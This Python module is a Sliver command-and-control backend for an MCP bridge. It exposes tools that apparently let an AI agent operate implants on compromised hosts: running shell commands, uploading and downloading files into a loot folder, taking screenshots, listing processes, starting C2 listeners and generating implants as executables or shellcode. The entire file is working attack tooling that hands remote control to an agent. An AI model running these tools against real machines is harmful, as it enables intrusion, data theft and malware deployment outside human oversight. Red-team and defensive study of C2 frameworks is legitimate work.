"""Sliver backend for the generic C2 MCP bridge (sliver-py gRPC client)."""

from __future__ import annotations

import asyncio
import base64
import glob
import json
import os
import time
from typing import Any

from .base import C2Backend, C2Error, Unsupported


def _attr(obj: Any, name: str, default: Any = None) -> Any:
    try:
        return getattr(obj, name)
    except Exception:
        return default


def _text(value: Any) -> str:
    if value is None:
        return ""
    if isinstance(value, (bytes, bytearray)):
        return bytes(value).decode("utf-8", "replace")
    return str(value)


def _clip(text: str, limit: int = 60000) -> str:
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n...[truncated, {len(text) - limit} more chars]"


def _json(obj: Any) -> str:
    return json.dumps(obj, ensure_ascii=False, indent=2, default=str)


def _shell_for(os_name: str, command: str) -> tuple[str, list[str]]:
    low = (os_name or "").lower()
    if "windows" in low:
        return "cmd.exe", ["/c", command]
    return "/bin/sh", ["-c", command]


def _exec_result(resp: Any) -> dict:
    stdout = _text(_attr(resp, "Stdout", b""))
    stderr = _text(_attr(resp, "Stderr", b""))
    out = stdout
    if stderr:
        out += ("\n" if out else "") + "[stderr]\n" + stderr
    result = {"exit_code": _attr(resp, "Status", 0), "output": _clip(out)}
    inner = _attr(resp, "Response", None)
    err = _attr(inner, "Err", "") if inner is not None else ""
    if err:
        result["error"] = err
    return result


def _session_dict(s: Any) -> dict:
    return {
        "id": _attr(s, "ID", ""),
        "kind": "session",
        "name": _attr(s, "Name", ""),
        "hostname": _attr(s, "Hostname", ""),
        "username": _attr(s, "Username", ""),
        "os": _attr(s, "OS", ""),
        "arch": _attr(s, "Arch", ""),
        "transport": _attr(s, "Transport", ""),
        "remote_address": _attr(s, "RemoteAddress", ""),
        "pid": _attr(s, "PID", 0),
        "active_c2": _attr(s, "ActiveC2", ""),
        "last_checkin": _attr(s, "LastCheckin", 0),
        "status": "dead" if _attr(s, "IsDead", False) else "active",
    }


def _beacon_dict(b: Any) -> dict:
    return {
        "id": _attr(b, "ID", ""),
        "kind": "beacon",
        "name": _attr(b, "Name", ""),
        "hostname": _attr(b, "Hostname", ""),
        "username": _attr(b, "Username", ""),
        "os": _attr(b, "OS", ""),
        "arch": _attr(b, "Arch", ""),
        "transport": _attr(b, "Transport", ""),
        "remote_address": _attr(b, "RemoteAddress", ""),
        "pid": _attr(b, "PID", 0),
        "interval": _attr(b, "Interval", 0),
        "jitter": _attr(b, "Jitter", 0),
        "last_checkin": _attr(b, "LastCheckin", 0),
        "next_checkin": _attr(b, "NextCheckin", 0),
        "status": "dead" if _attr(b, "IsDead", False) else "active",
    }


def _job_dict(j: Any) -> dict:
    return {
        "id": _attr(j, "ID", 0),
        "name": _attr(j, "Name", ""),
        "description": _attr(j, "Description", ""),
        "protocol": _attr(j, "Protocol", ""),
        "port": _attr(j, "Port", 0),
        "domains": list(_attr(j, "Domains", []) or []),
    }


class SliverBackend(C2Backend):
    name = "sliver"

    def __init__(self, config_path: str, loot_dir: str, timeout: int = 90):
        self.config_path = config_path
        self.loot_dir = loot_dir
        self.timeout = timeout
        self._client = None
        self._lock = asyncio.Lock()

    # --- connection ---------------------------------------------------------
    def resolve_config(self) -> str:
        candidates = []
        if self.config_path:
            candidates.append(os.path.expanduser(self.config_path))
        candidates.append(os.path.join(self.loot_dir, "sliver", "operator.cfg"))
        candidates.extend(sorted(glob.glob(os.path.expanduser("~/.sliver-client/configs/*.cfg"))))
        for p in candidates:
            if p and os.path.isfile(p):
                return p
        raise C2Error(
            "Sliver operator config not found. Put a multiplayer cfg at "
            f"{os.path.join(self.loot_dir, 'sliver', 'operator.cfg')} "
            "(sliver-server operator --name scope --lhost <ip> --permissions all) "
            "or set SLIVER_OPERATOR_CONFIG to its path."
        )

    async def client(self):
        if self._client is not None and self._client.is_connected():
            return self._client
        async with self._lock:
            if self._client is not None and self._client.is_connected():
                return self._client
            cfg_path = self.resolve_config()
            try:
                from sliver import SliverClient, SliverClientConfig
            except Exception as exc:
                raise C2Error(f"sliver-py is not importable: {exc}") from exc
            try:
                cfg = SliverClientConfig.parse_config_file(cfg_path)
            except Exception as exc:
                raise C2Error(f"cannot parse Sliver operator config: {exc}") from exc
            cli = SliverClient(cfg)
            try:
                await cli.connect()
            except Exception as exc:
                raise C2Error(f"cannot connect to Sliver server: {exc}") from exc
            self._client = cli
            return cli

    async def close(self) -> None:
        if self._client is not None:
            try:
                await self._client.close()
            except Exception:
                pass
            self._client = None

    async def capabilities(self) -> list[str]:
        return ["agents", "run_command", "upload_file", "download_file", "kill_agent",
                "listeners", "screenshot", "filesystem", "processes", "implant_generation"]

    # --- helpers ------------------------------------------------------------
    async def _resolve_agent(self, agent_id: str):
        """Return (kind, interactive_object, os_name) for a session or beacon ID."""
        cli = await self.client()
        kind = ""
        bare = agent_id
        if ":" in agent_id:
            prefix, rest = agent_id.split(":", 1)
            if prefix in ("session", "beacon"):
                kind, bare = prefix, rest
        if kind in ("", "session"):
            sess = await cli.interact_session(bare)
            if sess is not None:
                return "session", sess, _attr(sess, "os", "")
            if kind == "session":
                raise C2Error(f"session {bare} not found")
        if kind in ("", "beacon"):
            beacon = await cli.interact_beacon(bare)
            if beacon is not None:
                return "beacon", beacon, _attr(beacon, "os", "")
            if kind == "beacon":
                raise C2Error(f"beacon {bare} not found")
        raise C2Error(f"agent {agent_id} not found (neither session nor beacon)")

    async def _call(self, obj, method: str, *args: Any, timeout: int = 90, **kwargs: Any):
        res = await getattr(obj, method)(*args, **kwargs)
        if asyncio.isfuture(res):
            try:
                return await asyncio.wait_for(res, timeout=max(1, timeout))
            except asyncio.TimeoutError:
                raise C2Error(
                    f"beacon task queued but not completed within {timeout}s "
                    "(beacon check-in interval/jitter may be longer; retry the tool later)"
                )
        return res

    # --- core contract ------------------------------------------------------
    async def list_agents(self) -> list[dict]:
        cli = await self.client()
        sessions = await cli.sessions()
        beacons = await cli.beacons()
        out = [_session_dict(s) for s in sessions] + [_beacon_dict(b) for b in beacons]
        return out

    async def run_command(self, agent_id: str, command: str, timeout: int) -> dict:
        _kind, obj, os_name = await self._resolve_agent(agent_id)
        exe, argv = _shell_for(os_name, command)
        resp = await self._call(obj, "execute", exe, argv, True, timeout=timeout)
        return _exec_result(resp)

    async def upload_file(self, agent_id: str, remote_path: str, data: bytes, timeout: int) -> dict:
        _kind, obj, _os = await self._resolve_agent(agent_id)
        resp = await self._call(obj, "upload", remote_path, data, timeout=timeout)
        return {"path": _attr(resp, "Path", remote_path), "bytes": len(data), "ok": True}

    async def download_file(self, agent_id: str, remote_path: str, timeout: int) -> tuple[str, bytes]:
        _kind, obj, _os = await self._resolve_agent(agent_id)
        resp = await self._call(obj, "download", remote_path, False, timeout=timeout)
        data = _attr(resp, "Data", b"") or b""
        if not data:
            raise C2Error(f"download returned no data for {remote_path} (exists={_attr(resp, 'Exists', False)})")
        name = os.path.basename(remote_path.replace("\\", "/")) or "download.bin"
        return name, bytes(data)

    async def kill_agent(self, agent_id: str, force: bool = False) -> dict:
        cli = await self.client()
        kind = ""
        bare = agent_id
        if ":" in agent_id:
            prefix, rest = agent_id.split(":", 1)
            if prefix in ("session", "beacon"):
                kind, bare = prefix, rest
        if kind == "session":
            await cli.kill_session(bare, force=force)
            return {"agent_id": agent_id, "killed": True}
        if kind == "beacon":
            await cli.kill_beacon(bare)
            return {"agent_id": agent_id, "killed": True}
        # No explicit kind: try session then beacon.
        sess = await cli.session_by_id(bare)
        if sess is not None:
            await cli.kill_session(bare, force=force)
            return {"agent_id": agent_id, "kind": "session", "killed": True}
        beacon = await cli.beacon_by_id(bare)
        if beacon is not None:
            await cli.kill_beacon(bare)
            return {"agent_id": agent_id, "kind": "beacon", "killed": True}
        raise C2Error(f"agent {agent_id} not found")

    # --- optional listeners -------------------------------------------------
    async def list_listeners(self) -> list[dict]:
        cli = await self.client()
        return [_job_dict(j) for j in await cli.jobs()]

    async def start_listener(self, params: dict) -> dict:
        proto = (params.get("protocol") or "mtls").lower()
        lhost = params.get("lhost") or "0.0.0.0"
        lport = int(params.get("lport", 0) or 0)
        persistent = bool(params.get("persistent", False))
        cli = await self.client()
        if proto == "mtls":
            resp = await cli.start_mtls_listener(host=lhost, port=lport or 8888, persistent=persistent)
        elif proto == "http":
            resp = await cli.start_http_listener(host=lhost, port=lport or 80,
                                                 website=params.get("website", ""),
                                                 domain=params.get("domain", ""), persistent=persistent)
        elif proto == "https":
            resp = await cli.start_https_listener(host=lhost, port=lport or 443,
                                                  website=params.get("website", ""),
                                                  domain=params.get("domain", ""), persistent=persistent)
        elif proto == "dns":
            domains = params.get("domain", "")
            if isinstance(domains, str):
                domains = [d for d in domains.replace(",", " ").split() if d]
            if not domains:
                raise C2Error("domain is required for a dns listener (space/comma separated FQDNs ending with '.')")
            resp = await cli.start_dns_listener(domains=domains, host=lhost, port=lport or 53,
                                                persistent=persistent)
        else:
            raise C2Error("protocol must be one of mtls, http, https, dns")
        return {"listener": _job_dict(resp)}

    async def stop_listener(self, listener_id: Any) -> dict:
        cli = await self.client()
        await cli.kill_job(int(listener_id))
        return {"listener_id": int(listener_id), "stopped": True}

    # --- extra Sliver-specific MCP tools ------------------------------------
    def extra_tools(self) -> list[dict]:
        async def tool_list_processes(backend, args):
            timeout = int(args.get("timeout", backend.timeout))
            _kind, obj, _os = await backend._resolve_agent(args.get("agent_id", ""))
            resp = await backend._call(obj, "ps", timeout=timeout)
            procs = []
            for p in (_attr(resp, "Processes", []) or []):
                procs.append({
                    "pid": _attr(p, "Pid", 0),
                    "ppid": _attr(p, "Ppid", 0),
                    "executable": _attr(p, "Executable", ""),
                    "owner": _attr(p, "Owner", ""),
                    "architecture": _attr(p, "Architecture", ""),
                    "cmdline": list(_attr(p, "CmdLine", []) or []),
                })
            return _json({"count": len(procs), "processes": procs})

        async def tool_list_dir(backend, args):
            timeout = int(args.get("timeout", backend.timeout))
            _kind, obj, _os = await backend._resolve_agent(args.get("agent_id", ""))
            path = args.get("path", ".")
            resp = await backend._call(obj, "ls", path, timeout=timeout)
            files = []
            for f in (_attr(resp, "Files", []) or []):
                files.append({
                    "name": _attr(f, "Name", ""),
                    "is_dir": _attr(f, "IsDir", False),
                    "size": _attr(f, "Size", 0),
                    "mod_time": _attr(f, "ModTime", 0),
                    "mode": _attr(f, "Mode", ""),
                    "link": _attr(f, "Link", ""),
                })
            return _json({"path": _attr(resp, "Path", path), "exists": _attr(resp, "Exists", False), "files": files})

        async def tool_screenshot(backend, args):
            timeout = int(args.get("timeout", backend.timeout))
            _kind, obj, _os = await backend._resolve_agent(args.get("agent_id", ""))
            resp = await backend._call(obj, "screenshot", timeout=timeout)
            data = _attr(resp, "Data", b"") or b""
            if not data:
                raise C2Error("screenshot returned no data")
            out_dir = os.path.join(backend.loot_dir, "screenshots")
            os.makedirs(out_dir, exist_ok=True)
            dest = os.path.join(out_dir, f"{int(time.time())}_{str(args.get('agent_id', ''))[:8]}.png")
            with open(dest, "wb") as fh:
                fh.write(data)
            return _json({"saved_to": dest, "bytes": len(data)})

        async def tool_list_implants(backend, args):
            cli = await backend.client()
            builds = await cli.implant_builds()
            out = []
            for name, cfg in (builds or {}).items():
                out.append({
                    "name": name,
                    "id": _attr(cfg, "ID", ""),
                    "os": _attr(cfg, "GOOS", ""),
                    "arch": _attr(cfg, "GOARCH", ""),
                    "is_beacon": _attr(cfg, "IsBeacon", False),
                    "c2": [{"url": _attr(c, "URL", ""), "priority": _attr(c, "Priority", 0)}
                           for c in (_attr(cfg, "C2", []) or [])],
                })
            return _json({"count": len(out), "implants": out})

        async def tool_generate_implant(backend, args):
            name = args.get("name") or f"implant{int(time.time()) % 100000}"
            goos = args.get("os") or "linux"
            goarch = args.get("arch") or "amd64"
            c2_proto = (args.get("protocol") or "mtls").lower()
            lhost = args.get("lhost") or ""
            lport = int(args.get("lport", 0) or 0)
            if not lhost or not lport:
                raise C2Error("lhost and lport are required")
            scheme = {"mtls": "mtls", "http": "http", "https": "https", "dns": "dns"}.get(c2_proto)
            if not scheme:
                raise C2Error("protocol must be one of mtls, http, https, dns")
            fmt_name = (args.get("format") or "executable").upper()
            from sliver.protobuf import client_pb2
            fmt_map = {
                "SHARED_LIB": client_pb2.OutputFormat.SHARED_LIB,
                "SHELLCODE": client_pb2.OutputFormat.SHELLCODE,
                "EXECUTABLE": client_pb2.OutputFormat.EXECUTABLE,
                "SERVICE": client_pb2.OutputFormat.SERVICE,
            }
            if fmt_name not in fmt_map:
                raise C2Error("format must be executable, shared_lib, shellcode or service")
            cfg = client_pb2.ImplantConfig(
                Name=name,
                GOOS=goos,
                GOARCH=goarch,
                IsBeacon=bool(args.get("beacon", True)),
                BeaconInterval=int(args.get("beacon_interval", 60)),
                BeaconJitter=int(args.get("beacon_jitter", 30)),
                Format=fmt_map[fmt_name],
                IsSharedLib=fmt_name == "SHARED_LIB",
                IsShellcode=fmt_name == "SHELLCODE",
                C2=[client_pb2.ImplantC2(Priority=0, URL=f"{scheme}://{lhost}:{lport}")],
            )
            cli = await backend.client()
            try:
                gen = await cli.generate_implant(cfg)
            except Exception as exc:
                raise C2Error(f"Sliver Generate RPC failed: {exc}") from exc
            f = _attr(gen, "File", None)
            data = _attr(f, "Data", b"") if f is not None else b""
            fname = _attr(f, "Name", name) if f is not None else name
            if not data:
                raise C2Error("Generate returned no file data")
            out_dir = os.path.join(backend.loot_dir, "implants")
            os.makedirs(out_dir, exist_ok=True)
            dest = os.path.join(out_dir, fname)
            with open(dest, "wb") as fh:
                fh.write(data)
            return _json({"saved_to": dest, "bytes": len(data),
                          "implant_name": _attr(gen, "ImplantName", name)})

        return [
            {
                "name": "list_processes",
                "description": "Sliver: list processes on a session or beacon (pid, ppid, executable, owner, cmdline).",
                "inputSchema": {
                    "type": "object",
                    "properties": {"agent_id": {"type": "string"}, "timeout": {"type": "integer"}},
                    "required": ["agent_id"],
                },
                "handler": tool_list_processes,
            },
            {
                "name": "list_dir",
                "description": "Sliver: list a remote directory on a session or beacon.",
                "inputSchema": {
                    "type": "object",
                    "properties": {"agent_id": {"type": "string"}, "path": {"type": "string", "default": "."},
                                   "timeout": {"type": "integer"}},
                    "required": ["agent_id"],
                },
                "handler": tool_list_dir,
            },
            {
                "name": "screenshot",
                "description": "Sliver: take a screenshot on a session or beacon and save it under /app/loot/screenshots.",
                "inputSchema": {
                    "type": "object",
                    "properties": {"agent_id": {"type": "string"}, "timeout": {"type": "integer"}},
                    "required": ["agent_id"],
                },
                "handler": tool_screenshot,
            },
            {
                "name": "list_implants",
                "description": "Sliver: list previously generated implant builds (name, OS/arch, beacon flag, C2 URLs).",
                "inputSchema": {"type": "object", "properties": {}},
                "handler": tool_list_implants,
            },
            {
                "name": "generate_implant",
                "description": "Sliver: best-effort implant generation via Generate RPC into /app/loot/implants. May be rejected by Sliver >=1.7; if so generate with sliver-client on the Sliver server.",
                "inputSchema": {
                    "type": "object",
                    "properties": {
                        "name": {"type": "string"},
                        "os": {"type": "string", "enum": ["linux", "windows", "darwin"], "default": "linux"},
                        "arch": {"type": "string", "enum": ["amd64", "386", "arm64"], "default": "amd64"},
                        "protocol": {"type": "string", "enum": ["mtls", "http", "https", "dns"], "default": "mtls"},
                        "lhost": {"type": "string"},
                        "lport": {"type": "integer"},
                        "format": {"type": "string", "enum": ["executable", "shared_lib", "shellcode", "service"],
                                   "default": "executable"},
                        "beacon": {"type": "boolean", "default": True},
                        "beacon_interval": {"type": "integer", "default": 60},
                        "beacon_jitter": {"type": "integer", "default": 30},
                    },
                    "required": ["lhost", "lport"],
                },
                "handler": tool_generate_implant,
            },
        ]
